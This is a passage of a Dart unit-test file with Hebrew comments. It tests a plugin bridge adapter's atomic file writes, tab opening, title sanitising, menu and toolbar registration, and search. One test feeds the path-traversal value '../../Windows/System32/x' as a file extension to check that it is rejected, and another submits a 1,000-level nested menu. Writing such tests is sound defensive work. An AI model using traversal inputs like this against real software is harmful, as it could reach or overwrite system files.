      'כשל באמצע הכתיבה אינו פוגע בקובץ הקיים',
      () async {
        final file = File(p.join(tempDir.path, 'protected.docx'))
          ..writeAsStringSync('הגרסה שאסור לאבד');
        final adapter = buildAdapter(
          pickFile: ({allowedExtensions, title}) async => file.path,
        );
        final picked = await adapter.execute('fs', 'pickUserFile', {
          'access': 'readwrite',
        }) as Map;
        final ticket =
            await adapter.execute('fs', 'beginBinaryWrite', {}) as Map;
        await upload(ticket['uploadUrl'] as String, 'גרסה חדשה');

        // תיקייה לקריאה בלבד: ה-staging אינו יכול להיווצר, ולכן הכתיבה נכשלת
        // בדיוק בשלב שבו הקובץ המקורי עוד שלם.
        final dir = Directory(tempDir.path);
        // ההרשאה משוחזרת לערך קבוע ולא לזו שנקראה מהדיסק: `stat -f '%Lp'` הוא
        // תחביר BSD, וב-Linux הדגל `-f` מדפיס מידע על מערכת הקבצים ולא על
        // הקובץ. שם ה-chmod המשחזר קיבל זבל, התיקייה נשארה 555, ומחיקת תיקיית
        // ה-temp ב-tearDown נכשלה ב-EACCES — הבדיקה עברה במקומי ונפלה ב-CI.
        // 700 הוא ההרשאה שתיקיית temp מקבלת מ-createTemp בלאו הכי.
        const restoreMode = '700';
        Process.runSync('chmod', ['555', dir.path]);
        addTearDown(() => Process.runSync('chmod', [restoreMode, dir.path]));

        await expectLater(
          adapter.execute('fs', 'commitUserFileWrite', {
            'writeToken': ticket['writeToken'],
            'targetToken': picked['token'],
          }),
          throwsA(isA<Exception>()),
        );

        Process.runSync('chmod', [restoreMode, dir.path]);
        expect(file.readAsStringSync(), 'הגרסה שאסור לאבד');
        expect(
          Directory(
            tempDir.path,
          ).listSync().where((e) => e.path.endsWith('.otztmp')).toList(),
          isEmpty,
        );
      },
      skip: Platform.isWindows ? 'chmod אינו זמין ב-Windows' : null,
    );

    test('אין מסלול שכותב ישירות על קובץ היעד', () {
      // בדיקת מקור ולא בדיקת התנהגות, בכוונה: כדי לתפוס fallback של copy
      // צריך מצב שבו rename נכשל ו-copy מצליח, ואת זה אי אפשר לביים מקומית
      // (rename באותה תיקייה נכשל רק כשגם copy ייכשל). מה שכן אפשר לקבע הוא
      // שהמסלול הזה לא קיים בקוד — וזאת הדרישה: כשל rename נכשל, ולא מתדרדר
      // להעתקה לא אטומית על מסמך של המשתמש.
      final source = File(
        'lib/plugins/bridge/plugin_bridge_adapter.dart',
      ).readAsStringSync();
      final atomicWrite = source.substring(
        source.indexOf('Future<void> _atomicWrite('),
        source.indexOf('static const String _stagingExt'),
      );

      // קיבוע חיובי ולא רשימת איסורים: כל שורה שנוגעת ביעד מפורטת כאן, ולכן
      // כל דרך חדשה לכתוב אליו — copy, writeAsBytes, openWrite — מפילה את
      // הבדיקה. רשימת שלילות הייתה מפספסת בדיוק את הצורה שלא חשבנו עליה.
      final targetLines = atomicWrite
          .split('\n')
          .map((line) => line.trim())
          .where(
            (line) =>
                !line.startsWith('//') &&
                !line.startsWith('///') &&
                (line.contains('targetPath') || line.contains('target.')),
          )
          .toList();

      expect(targetLines, [
        'Future<void> _atomicWrite(File source, String targetPath) async {',
        'rejectPluginExecutable(targetPath);',
        'final target = File(targetPath);',
        'target.parent.path,',
        "'.\${p.basename(targetPath)}.\$suffix\$_stagingExt',",
        'await _sweepStagingLeftovers(target.parent);',
        'await staging.rename(targetPath);',
      ]);
    });

    test('כשל בהחלפת היעד אינו הורס אותו', () async {
      // יעד שהוא תיקייה: ה-copy ל-staging מצליח וה-rename נכשל. זה בדיוק
      // המסלול שבו fallback של copy היה כותב ישירות על היעד — כלומר על מסמך
      // של המשתמש, בלי אטומיות.
      final targetDir = Directory(p.join(tempDir.path, 'target-as-dir'))
        ..createSync();
      final marker = File(p.join(targetDir.path, 'inside.txt'))
        ..writeAsStringSync('התוכן שאסור לאבד');
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => null,
        pickSaveLocation: ({
          required suggestedName,
          allowedExtensions,
          title,
        }) async => targetDir.path,
      );

      final ticket = await adapter.execute('fs', 'beginBinaryWrite', {}) as Map;
      await upload(ticket['uploadUrl'] as String, 'DOCX');

      await expectLater(
        adapter.execute('fs', 'commitUserFileWrite', {
          'writeToken': ticket['writeToken'],
        }),
        throwsA(isA<Exception>()),
      );

      // היעד לא נדרס, מה שבתוכו שלם, ואין שאריות staging.
      expect(targetDir.existsSync(), isTrue);
      expect(marker.readAsStringSync(), 'התוכן שאסור לאבד');
      expect(
        Directory(
          tempDir.path,
        ).listSync().where((e) => e.path.endsWith('.otztmp')).toList(),
        isEmpty,
      );
    });

    test('ביטול „שמור בשם” מוחק את קובץ ההעלאה', () async {
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => null,
        pickSaveLocation: ({
          required suggestedName,
          allowedExtensions,
          title,
        }) async => null,
      );

      final ticket = await adapter.execute('fs', 'beginBinaryWrite', {}) as Map;
      await upload(ticket['uploadUrl'] as String, 'DOCX');
      final temp = File(
        '${privateWorkDirectory('otzaria_plugin_uploads').path}/'
        '${ticket['writeToken']}.part',
      );
      expect(temp.existsSync(), isTrue);

      await adapter.execute('fs', 'commitUserFileWrite', {
        'writeToken': ticket['writeToken'],
      });

      // ה-session נסגר ב-finally, ולכן ה-temp אינו נשאר יתום.
      expect(temp.existsSync(), isFalse);
      expect(fileServer.activeUploadsFor('test.plugin'), 0);
    });

    test('extension עם מפרידי נתיב אינו מגיע לדיאלוג', () async {
      String? seenName;
      List<String>? seenExtensions;
      final target = p.join(tempDir.path, 'clean.docx');
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => null,
        pickSaveLocation:
            ({required suggestedName, allowedExtensions, title}) async {
              seenName = suggestedName;
              seenExtensions = allowedExtensions;
              return target;
            },
      );

      final ticket = await adapter.execute('fs', 'beginBinaryWrite', {}) as Map;
      await upload(ticket['uploadUrl'] as String, 'DOCX');
      await adapter.execute('fs', 'commitUserFileWrite', {
        'writeToken': ticket['writeToken'],
        'suggestedName': 'מסמך',
        'extension': '../../Windows/System32/x',
      });

      // סיומת לא חוקית נזרקת לגמרי; אין מפרידי נתיב בשם ואין בסינון.
      expect(seenName, 'מסמך');
      expect(seenExtensions, isNull);
    });

    test('כתיבה ליעד שנמחק נדחית ומנקה את ה-grant', () async {
      final file = File(p.join(tempDir.path, 'gone.docx'))
        ..writeAsStringSync('x');
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => file.path,
      );

      final picked = await adapter.execute('fs', 'pickUserFile', {
        'access': 'readwrite',
      }) as Map;
      file.deleteSync();

      final ticket = await adapter.execute('fs', 'beginBinaryWrite', {}) as Map;
      await upload(ticket['uploadUrl'] as String, 'DOCX');

      await expectLater(
        adapter.execute('fs', 'commitUserFileWrite', {
          'writeToken': ticket['writeToken'],
          'targetToken': picked['token'],
        }),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('not_found'),
          ),
        ),
      );
      expect(grants(), isNot(contains(picked['token'])));
    });
  });

  group('PluginBridgeAdapter plugin.openSelf + context menu openPlugin', () {
    late PluginBridgeAdapter adapter;

    late _StubPluginRegistryRepository registry;

    setUp(() {
      registry = _StubPluginRegistryRepository();
      adapter = PluginBridgeAdapter(
        _buildInstalledPlugin(
          permissions: const ['navigation.write', 'reader.context_menu'],
        ),
        dependencies: _buildNetworkDeps(),
        pluginRepository: registry,
      );
    });

    tearDown(() {
      PluginPageLauncher.instance.navigator = null;
      // המשגר הוא singleton: openSelf רגיל בלי דף מוכן משאיר אירוע ממתין, והוא
      // היה נמסר לבדיקה הבאה של אותו תוסף.
      PluginPageLauncher.instance.markPageClosed('test.plugin');
      ContextMenuRegistry.instance.removeAll('test.plugin');
    });

    test('plugin.openSelf מנווט לדף התוסף עצמו', () async {
      final navigations = <String>[];
      PluginPageLauncher.instance.navigator = navigations.add;

      final result = await adapter.execute('plugin', 'openSelf', {
        'param': 'x',
      });

      expect(result, isTrue);
      expect(navigations, ['test.plugin']);
    });

    group('plugin.openSelf עם newTab', () {
      /// [openTabs] ברירת המחדל: כרטיסיה פתוחה אחת של התוסף עצמו.
      PluginBridgeAdapter adapterFor({
        required bool allowMultipleInstances,
        List<OpenedTab>? openTabs,
      }) => PluginBridgeAdapter(
        _buildInstalledPlugin(
          permissions: const ['navigation.write'],
          allowMultipleInstances: allowMultipleInstances,
        ),
        dependencies: _buildNetworkDeps(
          tabsBloc: _StubTabsBloc()
            ..currentState = TabsState(
              tabs: openTabs ?? [ToolTab(toolId: 'test.plugin', title: 'א')],
              currentTabIndex: 0,
            ),
        ),
        pluginRepository: registry,
      );

      /// רושם פותח מופעים לחלון הנוכחי ומנקה אותו בסוף הבדיקה. מחזיר את רשימת
      /// התוספים שהפותח נקרא עבורם.
      List<String> registerOpener(String? instanceId) {
        final opened = <String>[];
        String? opener(String pluginId) {
          opened.add(pluginId);
          return instanceId;
        }

        PluginPageLauncher.instance.registerInstanceOpener(
          AppWindowKeys.current,
          opener,
        );
        addTearDown(
          () => PluginPageLauncher.instance.unregisterInstanceOpener(
            AppWindowKeys.current,
            opener,
          ),
        );
        return opened;
      }

      Matcher throwsWith(String text) => throwsA(
        isA<Exception>().having((e) => e.toString(), 'message', contains(text)),
      );

      test('בלי allowMultipleInstances במניפסט → forbidden', () async {
        final opened = registerOpener('inst-new');

        await expectLater(
          adapterFor(
            allowMultipleInstances: false,
          ).execute('plugin', 'openSelf', {'newTab': true}),
          throwsWith('forbidden'),
        );
        expect(opened, isEmpty);
      });

      test('newTab שאינו בוליאני → invalid_params', () async {
        final opened = registerOpener('inst-new');

        await expectLater(
          adapterFor(
            allowMultipleInstances: true,
          ).execute('plugin', 'openSelf', {'newTab': 'yes'}),
          throwsWith('invalid_params'),
        );
        expect(opened, isEmpty);
      });

      test(
        'newTab: false מתנהג כמו openSelf רגיל — ממקד, בלי מופע חדש',
        () async {
          final opened = registerOpener('inst-new');
          final navigations = <String>[];
          PluginPageLauncher.instance.navigator = navigations.add;

          final result = await adapterFor(
            allowMultipleInstances: true,
          ).execute('plugin', 'openSelf', {'newTab': false});

          expect(result, isTrue);
          expect(navigations, ['test.plugin']);
          expect(opened, isEmpty);
        },
      );

      test('newTab: null מתנהג כמו openSelf רגיל', () async {
        final opened = registerOpener('inst-new');
        final navigations = <String>[];
        PluginPageLauncher.instance.navigator = navigations.add;

        final result = await adapterFor(
          allowMultipleInstances: false,
        ).execute('plugin', 'openSelf', {'newTab': null});

        expect(result, isTrue);
        expect(navigations, ['test.plugin']);
        expect(opened, isEmpty);
      });

      /// כמו [registerOpener], עם פותח שמקבל כותרת. מחזיר את הכותרות שהתקבלו.
      List<String?> registerTitledOpener(String instanceId) {
        final titles = <String?>[];
        String? opener(String pluginId) {
          titles.add(null);
          return instanceId;
        }

        String? titled(String pluginId, String? title) {
          titles.add(title);
          return instanceId;
        }

        PluginPageLauncher.instance.registerInstanceOpener(
          AppWindowKeys.current,
          opener,
          titledOpener: titled,
        );
        addTearDown(
          () => PluginPageLauncher.instance.unregisterInstanceOpener(
            AppWindowKeys.current,
            opener,
          ),
        );
        addTearDown(
          () => PluginPageLauncher.instance.markPageClosed(
            'test.plugin',
            instanceId: instanceId,
          ),
        );
        return titles;
      }

      group('title', () {
        test('title עם newTab מועבר לפותח המופעים', () async {
          final titles = registerTitledOpener('inst-new');

          final result = await adapterFor(
            allowMultipleInstances: true,
          ).execute('plugin', 'openSelf', {'newTab': true, 'title': 'ברכות ב'});

          expect(result, isTrue);
          expect(titles, ['ברכות ב']);
        });

        test('title מנוקה מרווחים ותווי בקרה', () async {
          final titles = registerTitledOpener('inst-new');

          await adapterFor(allowMultipleInstances: true).execute(
            'plugin',
            'openSelf',
            {'newTab': true, 'title': '  שבת\n\tב  '},
          );

          expect(titles, ['שבת ב']);
        });

        test('title ארוך נחתך ל-60 תווים', () async {
          final titles = registerTitledOpener('inst-new');

          await adapterFor(allowMultipleInstances: true).execute(
            'plugin',
            'openSelf',
            {'newTab': true, 'title': 'א' * 100},
          );

          expect(titles.single, 'א' * 60);
        });

        test('title נחתך לפי אשכולות גרפמה ולא באמצע emoji מורכב', () async {
          final titles = registerTitledOpener('inst-new');
          const familyEmoji = '👨‍👩‍👧‍👦';
          final prefix = 'א' * 59;
          final title =
              '$prefix$familyEmoji'
              'ב';

          await adapterFor(allowMultipleInstances: true).execute(
            'plugin',
            'openSelf',
            {'newTab': true, 'title': title},
          );

          expect(titles.single, '$prefix$familyEmoji');
        });

        test('title מסיר גם תווי בקרה מטווח C1', () async {
          final titles = registerTitledOpener('inst-new');
          final c1Controls = String.fromCharCodes([0x0085, 0x009F]);

          await adapterFor(allowMultipleInstances: true).execute(
            'plugin',
            'openSelf',
            {
              'newTab': true,
              'title':
                  '  שבת$c1Controls'
                  'ב  ',
            },
          );

          expect(titles, ['שבת ב']);
        });

        test('title ריק כמוהו כחסר — הכותרת הרגילה', () async {
          final titles = registerTitledOpener('inst-new');

          await adapterFor(
            allowMultipleInstances: true,
          ).execute('plugin', 'openSelf', {'newTab': true, 'title': '   '});

          expect(titles, [null]);
        });

        test('title שאינו מחרוזת → invalid_params', () async {
          final titles = registerTitledOpener('inst-new');

          await expectLater(
            adapterFor(
              allowMultipleInstances: true,
            ).execute('plugin', 'openSelf', {'newTab': true, 'title': 5}),
            throwsWith('invalid_params'),
          );
          expect(titles, isEmpty);
        });

        test('title בלי newTab → invalid_params', () async {
          final titles = registerTitledOpener('inst-new');

          await expectLater(
            adapterFor(
              allowMultipleInstances: true,
            ).execute('plugin', 'openSelf', {'title': 'כותרת'}),
            throwsWith('invalid_params'),
          );
          expect(titles, isEmpty);
        });

        test('title: null מתנהג כאילו לא סופק גם בלי newTab', () async {
          final navigations = <String>[];
          PluginPageLauncher.instance.navigator = navigations.add;

          final result = await adapterFor(
            allowMultipleInstances: false,
          ).execute('plugin', 'openSelf', {'title': null});

          expect(result, isTrue);
          expect(navigations, ['test.plugin']);
        });
      });

      for (final bad in <Object>[1, 0, 'true', <String, dynamic>{}, <int>[]]) {
        test(
          'newTab מסוג לא בוליאני (${bad.runtimeType}: $bad) נדחה',
          () async {
            final opened = registerOpener('inst-new');

            await expectLater(
              adapterFor(
                allowMultipleInstances: true,
              ).execute('plugin', 'openSelf', {'newTab': bad}),
              throwsWith('invalid_params'),
            );
            expect(opened, isEmpty);
          },
        );
      }

      for (final entry in <String, List<OpenedTab>>{
        'אין כרטיסיות פתוחות': const [],
        'פתוחה רק כרטיסיה של תוסף אחר': [
          ToolTab(toolId: 'other.plugin', title: 'ב'),
        ],
      }.entries) {
        test(
          'newTab: true כש${entry.key} — נפתחת הראשית כמו בפתיחה רגילה',
          () async {
            final opened = registerOpener('inst-new');
            final navigations = <String>[];
            PluginPageLauncher.instance.navigator = navigations.add;

            final result = await adapterFor(
              allowMultipleInstances: true,
              openTabs: entry.value,
            ).execute('plugin', 'openSelf', {'newTab': true});

            expect(result, isTrue);
            expect(navigations, ['test.plugin']);
            expect(opened, isEmpty);
          },
        );
      }

      test('חלון בלי פותח רשום → false ולא שגיאה', () async {
        final result = await adapterFor(
          allowMultipleInstances: true,
        ).execute('plugin', 'openSelf', {'newTab': true});

        expect(result, isFalse);
      });

      test('הפותח דחה את הבקשה (כלי לא זמין) → false', () async {
        registerOpener(null);

        final result = await adapterFor(
          allowMultipleInstances: true,
        ).execute('plugin', 'openSelf', {'newTab': true});

        expect(result, isFalse);
      });

      test('newTab: true פותח מופע חדש ומוסר את param רק אליו', () async {
        final opened = registerOpener('inst-new');
        final navigations = <String>[];
        PluginPageLauncher.instance.navigator = navigations.add;
        final dispatcher = PluginRuntimeDispatcher.instance;
        final existing = _RecordingWebViewController();
        final fresh = _RecordingWebViewController();
        dispatcher.repositoryForTesting = _EnabledRegistryRepo();
        dispatcher.registerController(
          'test.plugin',
          existing,
          instanceId: 'inst-old',
        );
        dispatcher.registerController(
          'test.plugin',
          fresh,
          instanceId: 'inst-new',
        );
        addTearDown(() {
          PluginPageLauncher.instance.markPageClosed(
            'test.plugin',
            instanceId: 'inst-old',
          );
          PluginPageLauncher.instance.markPageClosed(
            'test.plugin',
            instanceId: 'inst-new',
          );
          dispatcher.unregisterController(
            'test.plugin',
            instanceId: 'inst-old',
          );
          dispatcher.unregisterController(
            'test.plugin',
            instanceId: 'inst-new',
          );
          dispatcher.repositoryForTesting = PluginRegistryRepository();
        });
        PluginPageLauncher.instance.markPageReady(
          'test.plugin',
          instanceId: 'inst-old',
        );

        final result = await adapterFor(
          allowMultipleInstances: true,
        ).execute('plugin', 'openSelf', {'newTab': true, 'param': 'x'});
        PluginPageLauncher.instance.markPageReady(
          'test.plugin',
          instanceId: 'inst-new',
        );
        for (var i = 0; i < 400 && fresh.jsCalls.isEmpty; i++) {
          await Future<void>.delayed(const Duration(milliseconds: 5));
        }

        expect(result, isTrue);
        expect(opened, ['test.plugin']);
        expect(navigations, isEmpty, reason: 'לא ממקדים את הכרטיסייה הקיימת');
        expect(existing.jsCalls, isEmpty);
        expect(fresh.jsCalls.single, contains('plugin.page_opened'));
        expect(fresh.jsCalls.single, contains('"param":"x"'));
      });
    });

    test('plugin.openOther מנווט לתוסף היעד ומוסר לו openedBy', () async {
      registry.installed = [_buildInstalledPlugin(pluginId: 'other.plugin')];
      final navigations = <String>[];
      PluginPageLauncher.instance.navigator = navigations.add;
      final dispatcher = PluginRuntimeDispatcher.instance;
      final controller = _RecordingWebViewController();
      dispatcher.repositoryForTesting = _EnabledRegistryRepo();
      dispatcher.registerController('other.plugin', controller);
      addTearDown(() {
        PluginPageLauncher.instance.markPageClosed('other.plugin');
        dispatcher.unregisterController('other.plugin');
        dispatcher.repositoryForTesting = PluginRegistryRepository();
      });

      final result = await adapter.execute('plugin', 'openOther', {
        'pluginId': 'other.plugin',
        'param': 'x',
      });
      PluginPageLauncher.instance.markPageReady('other.plugin');
      await Future<void>.delayed(Duration.zero);

      expect(result, isTrue);
      expect(navigations, ['other.plugin']);
      expect(controller.jsCalls.single, contains('plugin.page_opened'));
      expect(controller.jsCalls.single, contains('"openedBy":"test.plugin"'));
    });

    test(
      'plugin.openOther על תוסף שאינו מותקן → not_found, בלי ניווט',
      () async {
        registry.installed = [_buildInstalledPlugin(pluginId: 'other.plugin')];
        final navigations = <String>[];
        PluginPageLauncher.instance.navigator = navigations.add;

        await expectLater(
          adapter.execute('plugin', 'openOther', {'pluginId': 'ghost.plugin'}),
          throwsA(
            isA<Exception>().having(
              (e) => e.toString(),
              'message',
              contains('not_found'),
            ),
          ),
        );
        expect(navigations, isEmpty);
      },
    );

    test('plugin.openOther ללא pluginId → invalid_params', () async {
      await expectLater(
        adapter.execute('plugin', 'openOther', <String, dynamic>{}),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('invalid_params'),
          ),
        ),
      );
    });

    test('addContextMenuItem שומר openPlugin ו-param ב-registry', () async {
      await adapter.execute('reader', 'addContextMenuItem', {
        'id': 'item-1',
        'label': 'פתח בתוסף',
        'openPlugin': true,
        'param': 'my-param',
      });

      final items = ContextMenuRegistry.instance.getAll();
      final item = items.single.$2;
      expect(items.single.$1, 'test.plugin');
      expect(item.openPlugin, isTrue);
      expect(item.param, 'my-param');
    });

    test('newTab בילד תפריט דורש הרשאת מופעים גם ברישום ובעדכון', () async {
      final children = [
        {
          'id': 'child',
          'title': 'פתח בחלונית נוספת',
          'openPlugin': true,
          'newTab': true,
        },
      ];
      final forbidden = throwsA(
        isA<Exception>().having(
          (e) => e.toString(),
          'message',
          contains('error.forbidden'),
        ),
      );
      await expectLater(
        adapter.execute('reader', 'addContextMenuItem', {
          'id': 'parent',
          'type': 'submenu',
          'title': 'תפריט',
          'children': children,
        }),
        forbidden,
      );
      expect(ContextMenuRegistry.instance.getAll(), isEmpty);
      await adapter.execute('reader', 'addContextMenuItem', {
        'id': 'parent',
        'type': 'submenu',
        'title': 'תפריט',
        'children': [
          {'id': 'plain', 'title': 'פתח'},
        ],
      });
      await expectLater(
        adapter.execute('reader', 'updateContextMenuItem', {
          'id': 'parent',
          'patch': {'children': children},
        }),
        forbidden,
      );
      expect(
        ContextMenuRegistry.instance.getAll().single.$2.children.single.id,
        'plain',
      );
    });

    test('newTab בילד סרגל דורש הצהרת מופעים', () async {
      final toolbar = PluginBridgeAdapter(
        _buildInstalledPlugin(
          permissions: const ['reader.toolbar'],
        ),
        dependencies: _buildNetworkDeps(),
        pluginRepository: registry,
      );
      await expectLater(
        toolbar.execute('reader', 'addToolbarItem', {
          'id': 'parent',
          'type': 'menu',
          'title': 'כלים',
          'icon': 'apps_24_regular',
          'children': [
            {'id': 'child', 'title': 'פתח', 'openPlugin': true, 'newTab': true},
          ],
        }),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('error.forbidden'),
          ),
        ),
      );
      expect(PluginToolbarRegistry.instance.getAll(), isEmpty);
    });

    test('newTab בנכד תפריט דורש הצהרה ומבנה עמוק נדחה כרגיל', () async {
      var item = <String, dynamic>{
        'id': 'leaf',
        'title': 'פתח',
        'openPlugin': true,
        'newTab': true,
      };
      for (var depth = 0; depth < 2; depth++) {
        item = {
          'id': 'parent-$depth',
          'title': 'תפריט',
          'type': 'submenu',
          'children': [item],
        };
      }
      await expectLater(
        adapter.execute('reader', 'addContextMenuItem', item),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('error.forbidden'),
          ),
        ),
      );
      for (var depth = 2; depth < 1000; depth++) {
        item = {
          'id': 'parent-$depth',
          'title': 'תפריט',
          'type': 'submenu',
          'children': [item],
        };
      }
      await expectLater(
        adapter.execute('reader', 'addContextMenuItem', item),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('error.invalid_params'),
          ),
        ),
      );
      expect(ContextMenuRegistry.instance.getAll(), isEmpty);
    });

    group('newTab בפריט תפריט הקשר', () {
      test('בלי allowMultipleInstances נדחה עם forbidden ולא נרשם', () async {
        await expectLater(
          adapter.execute('reader', 'addContextMenuItem', {
            'id': 'new-tab',
            'label': 'פתח',
            'openPlugin': true,
            'newTab': true,
          }),
          throwsA(
            isA<Exception>().having(
              (e) => e.toString(),
              'message',
              contains('error.forbidden'),
            ),
          ),
        );
        expect(ContextMenuRegistry.instance.getAll(), isEmpty);
      });

      test('עדכון שמוסיף newTab בלי allowMultipleInstances נדחה', () async {
        await adapter.execute('reader', 'addContextMenuItem', {
          'id': 'plain',
          'label': 'פתח',
          'openPlugin': true,
        });

        await expectLater(
          adapter.execute('reader', 'updateContextMenuItem', {
            'id': 'plain',
            'patch': {'newTab': true},
          }),
          throwsA(
            isA<Exception>().having(
              (e) => e.toString(),
              'message',
              contains('error.forbidden'),
            ),
          ),
        );
        expect(ContextMenuRegistry.instance.getAll().single.$2.newTab, isFalse);
      });

      test('עם allowMultipleInstances נרשם', () async {
        final multi = PluginBridgeAdapter(
          _buildInstalledPlugin(
            permissions: const ['navigation.write', 'reader.context_menu'],
            allowMultipleInstances: true,
          ),
          dependencies: _buildNetworkDeps(),
          pluginRepository: registry,
        );

        await multi.execute('reader', 'addContextMenuItem', {
          'id': 'new-tab',
          'label': 'פתח',
          'openPlugin': true,
          'newTab': true,
        });

        expect(ContextMenuRegistry.instance.getAll().single.$2.newTab, isTrue);
      });

      test('בלי openPlugin נדחה גם כשהתוסף מצהיר על מופעים', () async {
        final multi = PluginBridgeAdapter(
          _buildInstalledPlugin(
            permissions: const ['navigation.write', 'reader.context_menu'],
            allowMultipleInstances: true,
          ),
          dependencies: _buildNetworkDeps(),
          pluginRepository: registry,
        );

        await expectLater(
          multi.execute('reader', 'addContextMenuItem', {
            'id': 'bad',
            'label': 'פתח',
            'newTab': true,
          }),
          throwsA(
            predicate(
              (e) =>
                  e.toString().contains('error.invalid_params') &&
                  e.toString().contains('openPlugin'),
              'message contains error.invalid_params + openPlugin',
            ),
          ),
        );
        expect(ContextMenuRegistry.instance.getAll(), isEmpty);
      });
    });

    test('addContextMenuItem ללא הדגלים החדשים — ברירות מחדל', () async {
      await adapter.execute('reader', 'addContextMenuItem', {
        'id': 'item-2',
        'label': 'רגיל',
      });

      final item = ContextMenuRegistry.instance.getAll().single.$2;
      expect(item.openPlugin, isFalse);
      expect(item.param, isNull);
    });

    test(
      'updateContextMenuItem עם when על storage רושם את המפתח למעקב',
      () async {
        addTearDown(
          () => PluginConditionEvaluator.instance.removePlugin('test.plugin'),
        );
        registry.kv['default/flag'] = '"on"';

        await adapter.execute('reader', 'addContextMenuItem', {
          'id': 'item-3',
          'label': 'מותנה',
        });
        await adapter.execute('reader', 'updateContextMenuItem', {
          'id': 'item-3',
          'patch': {
            'when': {
              'storage': {'key': 'flag', 'equals': 'on'},
            },
          },
        });

        // בלי רישום המפתח, הערך הקיים ב-KV לא נטען והפריט היה מוסתר לצמיתות.
        expect(ContextMenuRegistry.instance.getAll(), hasLength(1));
      },
    );
  });

  group('PluginBridgeAdapter — reader.addToolbarItem', () {
    late PluginBridgeAdapter adapter;

    setUp(() {
      adapter = PluginBridgeAdapter(
        _buildInstalledPlugin(permissions: const ['reader.toolbar']),
        dependencies: _buildNetworkDeps(),
        pluginRepository: _StubPluginRegistryRepository(),
      );
    });

    tearDown(() {
      PluginToolbarRegistry.instance.removeAll('test.plugin');
    });

    test('addToolbarItem רושם לחצן ב-registry עם openPlugin ו-param', () async {
      final result = await adapter.execute('reader', 'addToolbarItem', {
        'id': 'mark',
        'title': 'סמן',
        'icon': 'bookmark_24_regular',
        'openPlugin': true,
        'param': 'my-param',
      });

      expect(result, isTrue);
      final records = PluginToolbarRegistry.instance.getAll();
      expect(records.single.$1, 'test.plugin');
      expect(records.single.$2.openPlugin, isTrue);
      expect(records.single.$2.param, 'my-param');
    });

    test('updateToolbarItem מעדכן ו-removeToolbarItem מסיר', () async {
      await adapter.execute('reader', 'addToolbarItem', {
        'id': 'mark',
        'title': 'סמן',
        'icon': 'bookmark_24_regular',
      });

      await adapter.execute('reader', 'updateToolbarItem', {
        'id': 'mark',
        'patch': {'title': 'סמן מחדש'},
      });
      expect(
        PluginToolbarRegistry.instance.getAll().single.$2.title,
        'סמן מחדש',
      );

      await adapter.execute('reader', 'removeToolbarItem', {'id': 'mark'});
      expect(PluginToolbarRegistry.instance.getAll(), isEmpty);
    });

    test('updateToolbarItem עם when על storage רושם את המפתח למעקב', () async {
      addTearDown(
        () => PluginConditionEvaluator.instance.removePlugin('test.plugin'),
      );
      final repo = _StubPluginRegistryRepository()..kv['default/flag'] = '"on"';
      final conditionedAdapter = PluginBridgeAdapter(
        _buildInstalledPlugin(permissions: const ['reader.toolbar']),
        dependencies: _buildNetworkDeps(),
        pluginRepository: repo,
      );

      await conditionedAdapter.execute('reader', 'addToolbarItem', {
        'id': 'mark',
        'title': 'סמן',
        'icon': 'bookmark_24_regular',
      });
      await conditionedAdapter.execute('reader', 'updateToolbarItem', {
        'id': 'mark',
        'patch': {
          'when': {
            'storage': {'key': 'flag', 'equals': 'on'},
          },
        },
      });

      expect(PluginToolbarRegistry.instance.getAll(), hasLength(1));
    });
  });

  group('PluginBridgeAdapter — book identity (id + type + bookId)', () {
    late _MockBookOpenCoordinator mockCoordinator;
    late _StubTabsBloc tabsBloc;

    PluginBridgeAdapter buildAdapter({
      required List<Book> books,
      List<OpenedTab> tabs = const [],
      int currentTabIndex = 0,
      SearchRepository? searchRepository,
      BookOpenCoordinator? readerCoordinator,
      TabsBloc? readerTabsBloc,
      Future<BookProtection> Function(Book)? bookProtectionResolver,
    }) {
      tabsBloc = _StubTabsBloc();
      if (tabs.isNotEmpty) {
        tabsBloc.currentState = TabsState(
          tabs: tabs,
          currentTabIndex: currentTabIndex,
        );
      }
      mockCoordinator = _MockBookOpenCoordinator();
      final category = Category(
        title: 'בדיקה',
        description: '',
        shortDescription: '',
        order: 0,
        subCategories: const [],
        books: books,
        parent: null,
      );
      final library = Library(categories: [category]);
      category.parent = library;
      DataRepository.instance.library = Future.value(library);

      return PluginBridgeAdapter(
        _buildInstalledPlugin(
          permissions: const ['reader.open', 'library.read'],
        ),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
          tabsBloc: readerTabsBloc ?? tabsBloc,
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: _StubCalendarCubit(
            _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
          ),
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: searchRepository ?? _MockSearchRepository(),
          bookProtectionResolver: bookProtectionResolver,
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: readerCoordinator ?? mockCoordinator,
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async => true,
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
        ),
        pluginRepository: _StubPluginRegistryRepository(),
      );
    }

    // --- search.query ---

    test(
      'search.query מעביר את כל הפרמטרים ומחזיר זהות ספר מלאה',
      () async {
        final stub = _StubSearchRepository()
          ..updates = [
            const SearchStreamUpdate(
              totalCount: 812,
              bookCounts: {'id:10': 812},
              results: [],
              truncated: false,
            ),
            SearchStreamUpdate(
              results: [
                SearchResult(
                  title: 'בראשית',
                  reference: 'בראשית, פרק א',
                  text: 'בראשית ברא',
                  id: BigInt.one,
                  segment: BigInt.from(12),
                  isPdf: false,
                  filePath: 'id:10',
                  mergedCount: 1,
                  merged: const <MergedSibling>[],
                  textStatus: TextStatus.ok,
                  continuesToNextLine: false,
                ),
              ],
              truncated: false,
            ),
          ];
        final adapter = buildAdapter(
          books: [TextBook(id: 10, title: 'בראשית')],
          searchRepository: stub,
        );

        final chunks = <Map<String, dynamic>>[];
        final completion = await adapter.execute(
          'search',
          'query',
          {
